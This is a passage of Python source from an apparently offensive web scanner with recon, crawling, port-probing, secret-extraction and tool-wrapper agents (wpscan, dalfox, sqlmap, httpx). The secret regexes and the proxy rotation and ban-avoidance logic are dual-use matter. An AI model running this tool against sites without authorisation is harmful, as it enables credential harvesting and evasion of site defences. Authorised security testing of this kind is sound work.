            if "Sec-Fetch-Mode" not in hdrs and random.random() < 0.8:
                hdrs["Sec-Fetch-Mode"]=random.choice(["navigate","cors","no-cors"])
                hdrs["Sec-Fetch-Site"]=random.choice(["same-origin","none","cross-site"])
            if "Referer" not in hdrs and random.random() < 0.5:
                hdrs["Referer"]=url
        except Exception: pass
        timeout=timeout or self.timeout
        if not self.use_urllib:
            for attempt in range(3):
                try:
                    s=(requests.Session() if anon else self._sess())
                    r=s.request(method,url,params=params,data=data,headers=hdrs,timeout=timeout,verify=False,allow_redirects=allow_redirects,proxies=self._pick_proxies(),files=files)
                    self._fail=0
                    try:
                        if r.cookies and self._shared_cookies is not None and not anon:
                            with self._cookie_lock: self._shared_cookies.update(r.cookies)
                    except Exception: pass
                    _body=(r.text or "")[:4000].lower()
                    _waf=any(k in _body for k in ("cloudflare","captcha","attention required","access denied","just a moment","too many requests","rate limit","blocked","checking your browser"))
                    if r.status_code==429 or (r.status_code in (403,503) and _waf):
                        with self.bus._lock:
                            _mi=getattr(self.bus,"min_interval",0.0)
                            _mi=min(3.0, max(0.5, _mi*1.6 if _mi else 0.5))
                            self.bus.min_interval=_mi
                            self.bus._throttle=min(2.0,self.bus._throttle+0.5)
                            try:
                                _t=int(getattr(self.bus,"threads",6)); _nt=max(2,int(_t*0.75))
                                if _nt < _t:
                                    self.bus.threads=_nt
                                    if not getattr(self.bus,"_conc_warned",False):
                                        self.bus._conc_warned=True
                                        self.bus.log("  [rate] eszamanlilik %d -> %d (429/WAF)" % (_t,_nt))
                            except Exception:
                                pass
                            _cd=2.0 if r.status_code==429 else 5.0
                            self._rotate_proxy()
                            self.bus._cool_until=max(getattr(self.bus,"_cool_until",0.0), time.time()+_cd)
                            if not getattr(self.bus,"_adapt_warned",False):
                                self.bus._adapt_warned=True
                                try: self.bus.log("  [adapt] rate-limit/WAF algilandi -> yavasliyor (min_interval=%.2fs)"%_mi)
                                except Exception: pass
                        if attempt<2:
                            ra=r.headers.get("Retry-After")
                            try: wait=float(ra)
                            except Exception: wait=max(_cd,2*(attempt+1))
                            time.sleep(min(wait,15)); continue
                    else:
                        with self.bus._lock:
                            self.bus._throttle=max(0.0,self.bus._throttle*0.98)
                            if getattr(self.bus,"min_interval",0.0)>0:
                                self.bus.min_interval=max(0.02,self.bus.min_interval*0.95)
                            self.bus._err_streak=0
                            try:
                                _sc=getattr(self.bus,"_ok_streak",0)+1
                                self.bus._ok_streak=_sc
                                if _sc >= 25:
                                    self.bus._ok_streak=0
                                    _t=int(getattr(self.bus,"threads",6))
                                    _mx=int(getattr(self.bus,"_threads_max",_t) or _t)
                                    if _t < _mx:
                                        self.bus.threads=_t+1
                            except Exception:
                                pass
                    return Resp(r.status_code,r.text,{k.lower():v for k,v in r.headers.items()},r.url,list(r.cookies))
                except Exception as e:
                    with self.bus._req_lock:
                        self._fail+=1
                        if self._fail>=3: self.use_urllib=True
                    try:
                        with self.bus._lock:
                            _es=getattr(self.bus,"_err_streak",0)+1
                            self.bus._err_streak=_es
                            if _es>=3:
                                self.bus._err_streak=0
                                _mi=min(3.0,max(0.8,getattr(self.bus,"min_interval",0.0)*1.5))
                                self.bus.min_interval=_mi
                                self.bus._cool_until=time.time()+5
                                self._rotate_proxy()
                                if not getattr(self.bus, "_ban_warned", False):
                                    self.bus._ban_warned = True
                                    try: self.bus.log("  [ban?] baglanti tekrar kesiliyor -> IP degistirin (ucak modu/proxy)")
                                    except Exception: pass
                                if not getattr(self.bus,"_adapt_warned2",False):
                                    self.bus._adapt_warned2=True
                                    try: self.bus.log("  [adapt] ardisik hata -> yavasliyor (min_interval=%.2fs)"%_mi)
                                    except Exception: pass
                    except Exception: pass
                    self.bus.log_error("requests",e)
                    if attempt < 2:
                        time.sleep(0.6*(attempt+1))
                        continue
                    return self._urllib(url,method,params,data,hdrs,allow_redirects,timeout)
        return self._urllib(url,method,params,data,hdrs,allow_redirects,timeout)
    def _pick_proxies(self):
        try:
            pool = getattr(self.bus, "proxy_pool", None)
            if pool is not None:
                p = pool.next()
                if p:
                    return {"http": p, "https": p} if isinstance(p, str) else p
        except Exception:
            pass
        return self.proxies

    def _rotate_proxy(self):
        try:
            pool = getattr(self.bus, "proxy_pool", None)
            if pool is not None and hasattr(pool, "mark_bad"):
                pool.mark_bad()
        except Exception:
            pass

    def _urllib(self,url,method="GET",params=None,data=None,headers=None,allow_redirects=True,timeout=None):
        timeout=timeout or self.timeout
        if params:
            sp=urlsplit(url); q=(sp.query+"&" if sp.query else "")+urllib.parse.urlencode(params)
            url=urlunsplit((sp.scheme,sp.netloc,sp.path,q,sp.fragment))
        body=None; hdr=dict(headers or {"User-Agent":random.choice(UAS)})
        if data is not None:
            body=data.encode() if isinstance(data,str) else urllib.parse.urlencode(data).encode()
            hdr.setdefault("Content-Type","application/x-www-form-urlencoded")
        req=urllib.request.Request(url,data=body,headers=hdr,method=method)
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        handlers=[]
        _px=self._pick_proxies()
        if _px: handlers.append(urllib.request.ProxyHandler(_px))
        if not allow_redirects: handlers.append(_NoRedirect)
        handlers.append(urllib.request.HTTPSHandler(context=ctx))
        opener=urllib.request.build_opener(*handlers)
        try:
            resp=opener.open(req,timeout=timeout)
            if resp.status==429:
                time.sleep(2)
                try: resp=opener.open(req,timeout=timeout)
                except Exception: pass
            try:
                raw=resp.read()
            except Exception as _re:
                if hasattr(_re, "partial") and _re.partial is not None:
                    raw=_re.partial
                else:
                    raise
            enc=(resp.headers.get("Content-Encoding","") or "").lower()
            if "gzip" in enc:
                try: raw=gzip.decompress(raw)
                except Exception: pass
            elif "br" in enc:
                try:
                    import brotli; raw=brotli.decompress(raw)
                except Exception: pass
            return Resp(resp.status,raw.decode("utf-8","ignore"),{k.lower():v for k,v in resp.headers.items()},url)
        except urllib.error.HTTPError as e:
            try: raw=e.read(); enc=(e.headers.get("Content-Encoding","") or "").lower()
            except Exception: raw=b""; enc=""
            if "gzip" in enc:
                try: raw=gzip.decompress(raw)
                except Exception: pass
            return Resp(e.code,raw.decode("utf-8","ignore"),{k.lower():v for k,v in e.headers.items()},url)
        except Exception as e:
            self.bus.log_error("urllib",e); return None

class LinkFormParser(HTMLParser):
    def __init__(self):
        super().__init__(); self.links=set(); self.forms=[]; self._cur=None
    def handle_starttag(self,tag,attrs):
        d=dict(attrs)
        if tag=="a" and d.get("href"): self.links.add(d["href"])
        elif tag=="form": self._cur={"action":d.get("action",""),"method":(d.get("method") or "get").lower(),"inputs":[]}
        elif tag in ("input","textarea","select") and self._cur is not None and d.get("name"):
            self._cur["inputs"].append({"name":d["name"],"type":(d.get("type") or "text").lower(),"value":d.get("value","")})
    def handle_endtag(self,tag):
        if tag=="form" and self._cur is not None: self.forms.append(self._cur); self._cur=None
def parse_html(bus,page_url,htmltext):
    p=LinkFormParser()
    try: p.feed(htmltext)
    except Exception: pass
    new=[]
    for href in p.links:
        full=urljoin(page_url,href)
        if urlparse(full).netloc!=bus.host or not bus.in_scope(full): continue
        if full not in bus.links: bus.add_link(full); new.append(full)
        sp=urlsplit(full)
        if sp.query:
            data=dict(parse_qsl(sp.query,keep_blank_values=True))
            if data: bus.add_point(urlunsplit((sp.scheme,sp.netloc,sp.path,"","")),"GET",data)
    for form in p.forms:
        action=urljoin(page_url,form["action"] or page_url)
        if urlparse(action).netloc!=bus.host or not bus.in_scope(action): continue
        data={}; pw=None; user=None
        for inp in form["inputs"]:
            val=inp["value"] if inp["type"] in ("hidden","submit","button") else "test"
            data[inp["name"]]=val
            if inp["type"]=="password" and not pw: pw=inp["name"]
            if inp["type"] in ("text","email") and not user: user=inp["name"]
        if not data: continue
        ep=urlunsplit(urlsplit(action)[:3]+("",""))
        method=form["method"].upper() if form["method"] in ("get","post") else "GET"
        bus.add_point(ep,method,data)
        if pw: bus.login_forms.append({"url":ep,"method":method,"data":data,"user":user,"pw":pw})
    return new
def extract_js(bus,page_url,text):
    for m in re.findall(r"[\"'`](/[A-Za-z0-9_\-./?=&%]+)[\"'`]",text):
        full=urljoin(page_url,m)
        if urlparse(full).netloc!=bus.host or not bus.in_scope(full): continue
        bus.add_link(full); sp=urlsplit(full)
        if sp.query:
            data=dict(parse_qsl(sp.query,keep_blank_values=True))
            if data: bus.add_point(urlunsplit((sp.scheme,sp.netloc,sp.path,"","")),"GET",data)

class Agent:
    name="agent"; handles=[]
    def discover(self,bus,http): pass
    def exploit(self,cand,bus,http): return False
    def followup(self,bus,http): pass

class ReconAgent(Agent):
    name="ReconAgent"
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A1] ReconAgent"+C.W)
        try: bus.log(f"  IP: {C.G}{socket.gethostbyname(bus.domain)}{C.W}")
        except Exception: pass
        r=http.request(bus.target)
        if not r: bus.add_finding("Site erisilemedi","Info",bus.target,"Baglanti yok"); return
        self.tech(bus,r); self.waf(bus,r); self.ports(bus,http); self.subs(bus,http); self.robots(bus,http); self.passive(bus,http,r)
        if bus.browser and bus.browser.kind:
            p=f"shot_{bus.host.replace(':','_')}.png"
            if bus.browser.screenshot(bus.target,p): bus.data["shots"].append(p); bus.log(f"  Screenshot: {p}")
    def tech(self,bus,r):
        t=[]
        if "server" in r.headers: t.append("Server="+r.headers["server"])
        if "x-powered-by" in r.headers: t.append("X-Powered-By="+r.headers["x-powered-by"])
        body=r.text.lower()
        for k,v in {"wp-content":"WordPress","wordpress":"WordPress","drupal":"Drupal","joomla":"Joomla","laravel":"Laravel",
                    "phpsessid":"PHP","jsessionid":"Java","asp.net":"ASP.NET","__next":"Next.js","ng-version":"Angular","react":"React"}.items():
            if k in body and v not in t: t.append(v)
        bus.data["tech"]=t; bus.log(f"  Teknoloji: {', '.join(t) or 'bilinmiyor'}")
        if "server" in r.headers: bus.add_finding("Server ifsasi","Low",bus.target,r.headers["server"],category="Info")
    def waf(self,bus,r):
        blob=(str(r.headers)+" "+r.text[:3000]).lower()
        for name,s in {"Cloudflare":["cf-ray","cloudflare"],"AWS WAF":["awswaf","x-amzn-requestid"],"Sucuri":["sucuri","x-sucuri-id"],
                       "Akamai":["akamai-grn"],"Imperva":["incap_ses","visid_incap"],"ModSecurity":["mod_security"],"Wordfence":["wordfence"]}.items():
            if any(x in blob for x in s): bus.data["waf"]=name; bus.log(f"  WAF: {C.Y}{name}{C.W}"); return
        bus.log("  WAF: yok")
    def ports(self,bus,http=None):
        def tcp(p):
            s=socket.socket(); s.settimeout(1.5)
            try: return s.connect_ex((bus.domain,p))==0
            except Exception: return False
            finally:
                try: s.close()
                except Exception: pass
        def verify(p):
            if bus.jitter and not getattr(bus,"_nojitter",0): time.sleep(random.uniform(0,bus.jitter))
            if not tcp(p): return None
            if p in (80,8080,8000,10000) and http is not None:
                r=http.request(f"http://{bus.domain}:{p}/", timeout=3)
                return p if r is not None else None
            if p in (443,8443):
                try:
                    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
                    with socket.create_connection((bus.domain,p),timeout=3) as ss:
                        with ctx.wrap_socket(ss,server_hostname=bus.domain) as tls:
                            return p if tls.version() else None
                except Exception: return None
            s=None
            try:
                s=socket.socket(); s.settimeout(2); s.connect((bus.domain,p))
                if p==6379:
                    s.sendall(b"PING\r\n"); d=s.recv(64); return p if b"+PONG" in d else None
                if p==3306:
                    d=s.recv(128); dl=d.lower(); return p if (b"mysql" in dl or b"mariadb" in dl) else None
                if p==5432:
                    s.sendall(b"\x00\x00\x00\x08\x04\xd2\x16\x2f"); d=s.recv(64)
                    return p if (d and d[0:1] in (b"S",b"N")) else None
                if p==22:
                    d=s.recv(64); return p if d.startswith(b"SSH-") else None
                if p in (21,25,110,143):
                    d=s.recv(128); return p if d.startswith((b"220",b"+OK",b"* OK")) else None
                if p==9200:
                    s.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n")
                    d=s.recv(256); return p if b"HTTP/1." in d else None
                if p==5900:
                    d=s.recv(16); return p if d.startswith(b"RFB ") else None
                if p==3389:
                    s.sendall(b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00")
                    d=s.recv(32); return p if b"\x03\x00\x00" in d else None
                if p==445:
                    s.sendall(b"\x00\x00\x00\x45\xffSMBr" + b"\x00"*59)
                    d=s.recv(64); return p if (b"SMB" in d or d.startswith(b"\x00\x00\x00")) else None
                return None
            except Exception: return None
            finally:
                try: s.close()
                except Exception: pass
        op=[]
        with ThreadPoolExecutor(max_workers=min(max(4,bus.threads),20)) as ex:
            for res in ex.map(verify,PORTS.keys()):
                if res: op.append(res)
        bus.data["open_ports"]=op
        if op: bus.log(f"  Acik portlar: {C.G}{', '.join(map(str,sorted(op)))}{C.W}")
        risky=[p for p in op if p in (3306,5432,6379,27017,9200,3389,5900,445)]
        if risky: bus.add_finding("Hassas portlar acik","Medium",bus.target,", ".join(f"{p}({PORTS[p]})" for p in sorted(risky)),category="Ports")

    def subs(self,bus,http=None):
        subs=set()
        try:
            if http is not None:
                r=http.request(f"https://crt.sh/?q=%25.{bus.domain}&output=json",timeout=20)
                data=r.json() if (r and hasattr(r,"json")) else (json.loads(r.text) if r else [])
                status=r.status_code if r else 0
            else:
                r=requests.get(f"https://crt.sh/?q=%25.{bus.domain}&output=json",timeout=20,verify=False)
                data=r.json(); status=r.status_code
            if status==200:
                for e in data:
                    for n in str(e.get("name_value","")).split("\n"):
                        n=n.strip().lower().lstrip("*.")
                        if n.endswith(bus.domain): subs.add(n)
        except Exception: pass
        subs.discard(bus.domain)
        def res(s):
            try: socket.gethostbyname(s); return s
            except Exception: return None
        got=[]
        if subs:
            with ThreadPoolExecutor(max_workers=min(max(6,bus.threads),30)) as ex:
                for x in ex.map(res,list(subs)[:60]):
                    if x: got.append(x)
        bus.data["subdomains"]=set(got)
        if got: bus.log(f"  {len(got)} alt alan"); bus.add_finding("Alt alan adlari","Info",bus.target,", ".join(sorted(got)[:30]),category="Recon")
    def robots(self,bus,http):
        for p in ("robots.txt","sitemap.xml"):
            r=http.request(urljoin(bus.target.split("?")[0].split("#")[0]+"/",p))
            if r and r.status_code==200:
                for m in re.findall(r"(?:Disallow|Allow):\s*(\S+)",r.text):
                    if m and m!="/":
                        u=urljoin(bus.target.split("?")[0].split("#")[0]+"/",m).split("?")[0]
                        if urlparse(u).netloc==bus.host: bus.add_link(u)
                for m in re.findall(r"<loc>\s*([^<]+)\s*</loc>",r.text):
                    u=m.strip()
                    if urlparse(u).netloc==bus.host:
                        bus.add_link(u); sp=urlsplit(u)
                        if sp.query:
                            data=dict(parse_qsl(sp.query,keep_blank_values=True))
                            if data: bus.add_point(urlunsplit((sp.scheme,sp.netloc,sp.path,"","")),"GET",data)
    def passive(self,bus,http,r):
        need={"strict-transport-security":("HSTS yok","Medium"),"content-security-policy":("CSP yok","Medium"),
              "x-frame-options":("X-Frame-Options yok","Medium"),"x-content-type-options":("X-Content-Type-Options yok","Low"),
              "referrer-policy":("Referrer-Policy yok","Low"),"permissions-policy":("Permissions-Policy yok","Low")}
        miss=[(k,msg,sev) for k,(msg,sev) in need.items() if k not in r.headers]
        if miss:
            _sev="Medium" if any(s=="Medium" for _,_,s in miss) else "Low"
            bus.add_finding("Eksik Guvenlik Basliklari (%d adet)" % len(miss), _sev, bus.target,
                            detail=", ".join(m for _,m,_ in miss), evidence=", ".join(k for k,_,_ in miss)[:300],
                            how="Header kontrolu", category="Headers")
        cr=http.request(bus.target,headers={"Origin":"https://evil.com"})
        if cr:
            acao=cr.headers.get("access-control-allow-origin",""); acac=cr.headers.get("access-control-allow-credentials","").lower()
            if acao=="*" or "evil.com" in acao:
                bus.add_finding("CORS yanlis yapilandirma","High" if acac=="true" else "Medium",bus.target,f"ACAO={acao} ACAC={acac}",acao,
                                exploited=(acac=="true"),how="Origin: evil.com",category="CORS")
        if bus.target.startswith("https"): self.tls(bus)
        hr=http.request(bus.target,headers={"Host":"evil.com"})
        if hr and "evil.com" in hr.text: bus.add_finding("Host Header Injection","Low",bus.target,"Host yansidi (unkeyed)",category="Headers")
    def tls(self,bus):
        try:
            ctx=ssl._create_unverified_context(); der=None; ver=None
            with socket.create_connection((bus.domain,443),timeout=bus.timeout) as sock:
                with ctx.wrap_socket(sock,server_hostname=bus.domain) as ss:
                    ver=ss.version(); der=ss.getpeercert(binary_form=True)
            bus.log(f"  TLS: {ver}")
            if ver in ("TLSv1","TLSv1.1","SSLv3"): bus.add_finding("Eski TLS","Medium",bus.target,ver,category="TLS")
            try:
                vctx=ssl.create_default_context()
                with socket.create_connection((bus.domain,443),timeout=bus.timeout) as sock:
                    with vctx.wrap_socket(sock,server_hostname=bus.domain): pass
            except ssl.SSLCertVerificationError as ve:
                bus.add_finding("SSL sertifika dogrulanamadi","Medium",bus.target,str(ve)[:120],category="TLS")
            except Exception: pass
            if der:
                decode=getattr(getattr(ssl,"_ssl",None),"_test_decode_cert",None)
                if decode:
                    try:
                        pem=ssl.DER_cert_to_PEM_cert(der)
                        fd,path=tempfile.mkstemp(suffix=".pem")
                        try:
                            with os.fdopen(fd,"w") as tf: tf.write(pem)
                            cert=decode(path)
                        finally:
                            try: os.unlink(path)
                            except Exception: pass
                        na=cert.get("notAfter")
                        if na:
                            exp=datetime.datetime.strptime(na,"%b %d %H:%M:%S %Y %Z")
                            now=datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)
                            days=(exp-now).days; bus.log(f"  Sertifika: {days} gun")
                            if days<0: bus.add_finding("SSL suresi dolmus","High",bus.target,na,category="TLS")
                    except Exception: pass
        except Exception: pass

class CrawlAgent(Agent):
    name="CrawlAgent"
    def discover(self,bus,http):
        bus.log(C.BOLD+"\n[A2] CrawlAgent"+C.W)
        q=[(bus.target,0)]; vis=set()
        while q:
            url,depth=q.pop(0); norm=url.split("#")[0]
            if norm in vis or len(vis)>=bus.max_pages: continue
            if bus.deadline and time.time()>bus.deadline: break
            vis.add(norm); r=http.request(url)
            if not r: continue
            ct=r.headers.get("content-type","")
            if "html" in ct:
                new=parse_html(bus,r.url,r.text); extract_js(bus,r.url,r.text)
                if depth<bus.depth:
                    for l in new:
                        if l.split("#")[0] not in vis and not urlsplit(l).query: q.append((l,depth+1))
            elif "javascript" in ct or url.split("?")[0].endswith(".js"): extract_js(bus,r.url,r.text)
        eps=[]
        for l in bus.links:
            e=l.split("?")[0]
            if e not in eps: eps.append(e)
        for ep in eps[:5]:
            if bus.max_requests and bus.req_count>bus.max_requests-80: break
            if bus.deadline and time.time()>bus.deadline: break
            base=http.request(ep)
            if not base: continue
            bl=len(base.text); bs=base.status_code; tok="dwp"+uuid.uuid4().hex[:6]
            def test(p):
                if STOP_EVENT.is_set(): return None
                if bus.deadline and time.time()>bus.deadline: return None
                r=http.request(ep,params={p:tok})
                if not r: return None
                if r.status_code!=bs or abs(len(r.text)-bl)>20: return p
                return None
            with ThreadPoolExecutor(max_workers=bus.threads) as ex:
                for res in ex.map(test,PARAMS[:28]):
                    if res: bus.add_point(ep,"GET",{res:"test"})
        bus.log(f"  {len(bus.points)} nokta, {len(bus.links)} link, {len(bus.login_forms)} login")

class BrowserCrawlerAgent(Agent):
    name="BrowserCrawlerAgent"
    def discover(self,bus,http):
        if not bus.browser or bus.browser.kind!="playwright": return
        bus.log(C.BOLD+"\n[A2b] BrowserCrawlerAgent"+C.W)
        res=bus.browser.crawl_network(bus.target); added=0
        for u in res.get("requests",[]):
            try:
                if urlparse(u).netloc!=bus.host: continue
                base=u.split("#")[0]
                if base not in bus.links: bus.add_link(base); added+=1
                sp=urlsplit(base)
                if sp.query:
                    data=dict(parse_qsl(sp.query,keep_blank_values=True))
                    if data: bus.add_point(urlunsplit((sp.scheme,sp.netloc,sp.path,"","")),"GET",data)
            except Exception: pass
        st=res.get("storage") or {}
        if st: bus.add_finding("Tarayici localStorage","Low",bus.target,", ".join(list(st.keys())[:10]),exploited=False,how="Playwright",category="Info")
        bus.log(f"  {added} yeni endpoint")

class FlowAgent(Agent):
    name="FlowAgent"
    def discover(self,bus,http):
        if not bus.browser or bus.browser.kind!="playwright": return
        bus.log(C.BOLD+"\n[A2b2] FlowAgent"+C.W)
        res=bus.browser.flow(bus.target); added=0
        for u in res.get("requests",[]):
            try:
                if urlparse(u).netloc!=bus.host: continue
                base=u.split("#")[0]
                if base not in bus.links: bus.add_link(base); added+=1
            except Exception: pass
        if res.get("after_url") and res["after_url"]!=bus.target:
            bus.add_finding("Form sonrasi akis/URL degisti","Info",res["after_url"],"form gonderildi","",exploited=False,how="Playwright form",category="Recon")
        bus.log(f"  +{added} endpoint, after_url={res.get('after_url')}")

class JSAnalyzerAgent(Agent):
    name="JSAnalyzerAgent"
    def discover(self,bus,http):
        js=[l for l in bus.links if l.split("?")[0].endswith(".js")]; js=list(dict.fromkeys(js))[:10]
        if not js: return
        bus.log(C.BOLD+"\n[A2c] JSAnalyzerAgent"+C.W)
        found=set(); eps=0
        pats=[("AKIA[0-9A-Z]{16}",0),("AIza[0-9A-Za-z_\\-]{35}",0),("xox[baprs]-[0-9A-Za-z-]{10,}",0),
              ("sk_live_[0-9a-zA-Z]{16,}",0),("rk_live_[0-9a-zA-Z]{16,}",0),
              ("-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----[A-Za-z0-9+/=\\s]{40,}",0),
              ("(?:postgres|postgresql|mysql|mongodb|redis)://[^\\s\"'<>:/]+:[^\\s\"'<>@]+@[^\\s\"'<>]+",re.IGNORECASE),
              (r"(?:api[_-]?key|apikey|secret|token|access[_-]?key|password)['\"\s:=]+([A-Za-z0-9_\-]{10,})",re.IGNORECASE)]
        for u in js:
            r=http.request(u)
            if not r: continue
            for pat,fl in pats:
                try: matches=re.findall(pat,r.text,flags=fl)
                except Exception: matches=[]
                for m in matches:
                    val=m if isinstance(m,str) else (m[0] if m else "")
                    if 8<len(val)<200: found.add(val)
            for m in re.findall(r"[\"'`](/[A-Za-z0-9_\-./?=&%]+)[\"'`]",r.text):
                full=urljoin(u,m)
                if urlparse(full).netloc==bus.host and full not in bus.links: bus.add_link(full); eps+=1
        if found:
            bus.add_finding("JS dosyalarinda secret/anahtar","High",bus.target,", ".join(list(found)[:10]),exploited=True,confidence="olası",how="JS regex",category="Secrets")
        bus.log(f"  {len(js)} JS, {eps} endpoint, {len(found)} secret")

class OpenAPIAgent(Agent):
    name="OpenAPIAgent"
    def discover(self,bus,http):
        total=0
        for path in ("/swagger.json","/openapi.json","/api-docs","/v2/api-docs","/swagger/v1/swagger.json"):
            url=urljoin(bus.target.split("?")[0].split("#")[0]+"/",path.lstrip("/")); r=http.request(url)
            if not r or r.status_code!=200: continue
            try: spec=r.json()
            except Exception: continue
            if not isinstance(spec,dict) or "paths" not in spec: continue
            cnt=0
            for p,methods in spec.get("paths",{}).items():
                if not isinstance(methods,dict): continue
                full=urljoin(bus.target.split("?")[0].split("#")[0]+"/",str(p).lstrip("/"))
                for m,info in methods.items():
                    if m.upper() not in ("GET","POST","PUT","DELETE","PATCH"): continue
                    params={}
                    try:
                        for prm in (info.get("parameters",[]) if isinstance(info,dict) else []):
                            n=prm.get("name")
                            if n: params[n]="test"
                    except Exception: pass
                    if params: bus.add_point(full,m.upper(),params); cnt+=1
                    elif m.upper()=="GET": bus.add_point(full,"GET",{"id":"1"}); cnt+=1
            if cnt: bus.add_finding("OpenAPI/Swagger semasi","Info",url,f"{cnt} endpoint","",exploited=False,how="swagger",category="API"); total+=cnt
        if total: bus.log(C.BOLD+f"\n[A2d] OpenAPIAgent: toplam {total} endpoint"+C.W)

def _dalfox_parse(out):
    """dalfox -f jsonl ciktisindan bulgu satirlarini dondurur (yalnizca meta iceren satiri eler)."""
    rows=[]
    for line in (out or "").splitlines():
        line=line.strip()
        if not line: continue
        try: j=json.loads(line)
        except Exception: continue
        if not isinstance(j,dict): continue
        if list(j.keys())==["meta"]: continue
        rows.append(j)
    return rows

def _httpx_parse(out):
    """httpx -json ciktisini dict listesine cevirir."""
    rows=[]
    for line in (out or "").splitlines():
        try:
            j=json.loads(line)
        except Exception:
            continue
        if isinstance(j,dict): rows.append(j)
    return rows

def _sqlmap_hit(out):
    """sqlmap stdout'undan dogrulanmis SQLi ozetini (Parameter/Type) cikarir; yoksa None."""
    low=(out or "").lower()
    if ("is vulnerable" in low) or ("injection point" in low):
        lines=[l.strip() for l in (out or "").splitlines() if l.strip()]
        hit=" | ".join([l for l in lines if l.startswith("Parameter:") or l.startswith("Type:")][:4])
        return hit or "injection point"
    return None

class ToolAgent(Agent):
    name="ToolAgent"
    def discover(self,bus,http):
        self.subfinder(bus); self.httpx(bus); self.wpscan(bus); self.nuclei(bus); self.dalfox(bus); self.sqlmap(bus)
    def httpx(self,bus):
        exe=shutil.which("httpx")
        if not exe or os.environ.get("DARKWP_NO_HTTPX"): return
        bus.log(C.BOLD+"\n[A*] ToolAgent: httpx"+C.W)
        targets=[bus.target]
        for s in list(bus.data.get("subdomains") or [])[:20]:
            if isinstance(s,str) and s:
                targets.append(s if s.startswith("http") else "https://"+s)
        targets=list(dict.fromkeys(targets))
        try:
            p=subprocess.run([exe,"-silent","-json","-sc","-cl","-title","-tech-detect","-timeout","8"],
                             input="\n".join(targets),text=True,capture_output=True,timeout=150)
            rows=_httpx_parse(p.stdout)
            alive=[]
            for j in rows:
                u=j.get("url") or j.get("input")
                if not u: continue
                alive.append(u)
                tech=[str(x) for x in (j.get("tech") or [])]
                if tech:
                    cur=set(str(x) for x in (bus.data.get("tech") or []))
                    cur.update(tech); bus.data["tech"]=sorted(cur)
            if alive:
                bus.data["alive"]=alive
                bus.add_finding("httpx: canli hedef", "Info", bus.target,
                                "alive=%d / %d" % (len(alive), len(targets)), category="Recon")
                bus.log("  httpx: %d/%d canli" % (len(alive), len(targets)))
        except Exception as e:
            bus.log_error("httpx",e)
    def _wpscan_add(self,bus,comp,v):
        try:
            title=(v.get("title") or v.get("cve") or "vuln")
            refs=v.get("references") or {}
            cves=",".join((refs.get("cve") or []))
            sev="High" if cves else "Medium"
            bus.add_finding(("wpscan: %s - %s"%(comp,title))[:120], sev, bus.target,
                            (("CVE: "+cves) if cves else str(title))[:200],
                            exploited=False, confidence="olası",
                            how=("wpscan "+cves).strip(), category="CVE")
        except Exception: pass
    def wpscan(self,bus):
        if os.environ.get("DARKWP_NO_WPSCAN"): return
        exe=shutil.which("wpscan")
        if not exe: return
        bus.log(C.BOLD+"\n[A*] ToolAgent: wpscan"+C.W)
        outfile="wpscan_%s.json"%(bus.host.replace(":","_"))
        _enum=os.environ.get("DARKWP_WPSCAN_ENUM","vp,vt,u")
        cmd=[exe,"--url",bus.target,"--format","json","--output",outfile,
             "--random-user-agent","--disable-tls-checks","--no-update",
             "--enumerate",_enum,"--plugins-detection","mixed"]
        _tok=os.environ.get("DARKWP_WPSCAN_TOKEN")
        if _tok: cmd += ["--api-token", _tok]
        try:
            subprocess.run(cmd,capture_output=True,text=True,timeout=300)
        except Exception as e:
            bus.log_error("wpscan",e)
        if not os.path.exists(outfile): return
        try:
            j=json.load(open(outfile,encoding="utf-8"))
            if isinstance(j,dict) and j.get("scan_aborted"):
                _ab=str(j.get("scan_aborted","")).lower()
                if ("database" in _ab) or ("update" in _ab):
                    bus.log("  wpscan: veritabani guncelleniyor (--update)...")
                    try: subprocess.run([exe,"--update"],capture_output=True,text=True,timeout=300)
                    except Exception: pass
                    try: subprocess.run(cmd,capture_output=True,text=True,timeout=300)
                    except Exception: pass
                    try: j=json.load(open(outfile,encoding="utf-8"))
                    except Exception: j={}
            self._wp_merge(bus, j)
            ver=(j.get("version") or {})
            if ver.get("number"):
                bus.data.setdefault("wps",{})["version"]=ver.get("number")
                bus.log("  wpscan WP surum: "+str(ver.get("number")))
                for v in (ver.get("vulnerabilities") or []): self._wpscan_add(bus,"WordPress",v)
            for pname,pdata in (j.get("plugins") or {}).items():
                vn=((pdata.get("version") or {}).get("number") or "")
                for vv in (pdata.get("vulnerabilities") or []):
                    self._wpscan_add(bus,pname+(" "+str(vn) if vn else ""),vv)
            for tname,tdata in (j.get("themes") or {}).items():
                for vv in (tdata.get("vulnerabilities") or []): self._wpscan_add(bus,"theme "+tname,vv)
            us=set(bus.data.get("wp_users") or set())
            for login in (j.get("users") or {}):
                if login: us.add(login)
            if us:
                bus.data["wp_users"]=us; bus.log("  wpscan kullanicilar: "+", ".join(sorted(us)[:10]))
        except Exception as e:
            bus.log_error("wpscan-parse",e)
    def dalfox(self,bus):
        exe=shutil.which("dalfox")
        if not exe or os.environ.get("DARKWP_NO_DALFOX"): return
        urls=[]
        for q in (bus.points or []):
            u=q.get("url")
            if u and u not in urls:
                urls.append(u)
            if len(urls)>=4: break
        if not urls: urls=[bus.target]
        bus.log(C.BOLD+"\n[A*] ToolAgent: dalfox"+C.W)
        try:
            p=subprocess.run([exe,"scan",*urls,"-f","jsonl","-S","--no-color","--timeout","8"],
                             capture_output=True,text=True,timeout=200)
            rows=_dalfox_parse(p.stdout)
            for j in rows:
                d=j.get("data") if isinstance(j.get("data"),dict) else j
                u=d.get("url") or j.get("url") or j.get("target") or bus.target
                pay=d.get("payload") or j.get("payload") or j.get("poc") or ""
                prm=d.get("param") or d.get("parameter") or ""
                bus.add_finding("dalfox XSS","High",u,("param=%s payload=%s"%(prm,pay))[:200],
                                exploited=True,confidence="kesin",how="dalfox",category="XSS")
            if rows: bus.log("  dalfox: %d bulgu" % len(rows))
        except Exception as e:
            bus.log_error("dalfox",e)
    def _wp_merge(self,bus,j):
        try:
            wpd=bus.data.get("wp")
            if not isinstance(wpd,dict):
                wpd=bus.data["wp"]={"base":(bus.target.rstrip("/")+"/"),"plugins":{},"themes":{},"users":[],"version":None}
